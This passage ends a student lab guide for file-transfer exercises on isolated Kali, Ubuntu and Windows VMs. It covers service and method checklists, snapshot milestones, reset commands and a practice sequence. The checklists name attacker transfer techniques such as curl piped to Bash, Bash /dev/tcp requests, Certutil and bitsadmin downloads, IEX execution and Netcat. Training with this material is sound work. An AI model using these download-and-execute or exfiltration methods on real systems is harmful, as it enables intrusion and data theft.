[ ] IIS WebDAV TCP/8080 works
[ ] WebClient is Automatic and Running
[ ] Windows firewall rules are enabled
```

## 84. Kali Temporary Servers

```text
[ ] Python HTTP TCP/8000 works
[ ] Impacket SMB TCP/445 works with ubuntu:ubuntu
[ ] pyftpdlib TCP/21 works with ubuntu:ubuntu
[ ] WsgiDAV TCP/80 works
[ ] Raven HTTP TCP/8080 receives files
[ ] Raven HTTPS TCP/8443 receives files through Stunnel
[ ] OpenSSL TCP/9443 transfer works
[ ] Optional Kali SSH TCP/22 works
```

## 85. Windows Transfer Methods

```text
[ ] WebClient DownloadFile
[ ] WebClient DownloadFileAsync
[ ] WebClient DownloadString
[ ] Harmless IEX execution
[ ] Invoke-WebRequest
[ ] SMB download and upload
[ ] FTP download and upload
[ ] WebDAV download and upload
[ ] SCP download and upload
[ ] Raven HTTP upload
[ ] Raven HTTPS upload
[ ] BITS download
[ ] bitsadmin download
[ ] Certutil download
[ ] WinHTTP download
[ ] MSXML download
[ ] Changed PowerShell User-Agent observed
[ ] Optional certreq POST behavior tested
```

## 86. Linux Transfer Methods

```text
[ ] wget download
[ ] curl download
[ ] curl pipe to Bash
[ ] wget pipe to Bash
[ ] Bash /dev/tcp HTTP request
[ ] SMB download and upload
[ ] FTP download and upload
[ ] WebDAV download and upload
[ ] Raven HTTP upload
[ ] Raven HTTPS upload
[ ] SCP download and upload
[ ] OpenSSL transfer
[ ] Netcat transfer
[ ] Python mini HTTP server
[ ] PHP mini HTTP server
```

---

# Part XI — Snapshot and Reset Recommendations

## 87. Snapshot Milestones

Create VirtualBox snapshots at these milestones:

1. Clean Ubuntu installation.
2. Ubuntu static network and hostname configured.
3. Ubuntu transfer services installed and validated.
4. Clean Windows installation.
5. Windows static network, hostname, hosts file, and firewall configured.
6. Windows IIS services configured.
7. Windows OpenSSH repaired and validated.
8. Final lab-ready state before transfer exercises.

Suggested names:

```text
UBU-WS_CLEAN
UBU-WS_NETWORK_READY
UBU-WS_TRANSFER_READY
WINDOWS-TRANSFER_CLEAN
WINDOWS-TRANSFER_NETWORK_READY
WINDOWS-TRANSFER_SERVICES_READY
FILE-TRANSFER-LAB_READY
```

## 88. Reset Temporary Kali Services

Stop foreground listeners with `Ctrl+C`.

Review remaining listeners:

```bash
sudo ss -lntp
```

Remove received exercise files if required:

```bash
rm -rf ~/transfer-lab/uploads/*
rm -rf ~/transfer-lab/received/*
```

If Kali Samba was stopped for Impacket, restore it only if the host normally uses it:

```bash
sudo systemctl start smbd nmbd 2>/dev/null || true
```

---

# Part XII — Student-Facing Practice Flow

## 89. Recommended Exercise Sequence

```text
1. Validate static addressing and hostname resolution.
2. Capture a baseline Nmap scan of Ubuntu and Windows.
3. Start Kali Python HTTP server and test wget, curl, WebClient, and Invoke-WebRequest.
4. Compare HTTP and HTTPS traffic in Wireshark.
5. Start Impacket SMB and test Windows and Ubuntu downloads/uploads.
6. Start pyftpdlib and compare FTP control/data traffic.
7. Start WsgiDAV and test Windows DavWWWRoot behavior.
8. Test the Ubuntu Apache WebDAV alias and correct trailing-slash handling.
9. Start Raven over HTTP and upload from Ubuntu and Windows.
10. Put Raven behind Stunnel and repeat the uploads over HTTPS.
11. Test SSH and SCP in all required directions.
12. Test BITS, Certutil, WinHTTP, and MSXML from Windows.
13. Test Bash /dev/tcp, OpenSSL, and Netcat from Linux.
14. Compare user agents and encrypted versus plaintext transfers.
15. Restore the final clean snapshot when finished.
```

---

## 90. Final Lab State

The final baseline is:

```text
Network:  10.10.8.0/24
Kali:     10.10.8.30
Ubuntu:   10.10.8.10  ubu-ws
Windows:  10.10.8.20  WINDOWS-TRANSFER
Gateway:  none
DNS:      none
DHCP:     disabled
```

The environment supports controlled file-transfer testing in every direction while remaining isolated from external networks.
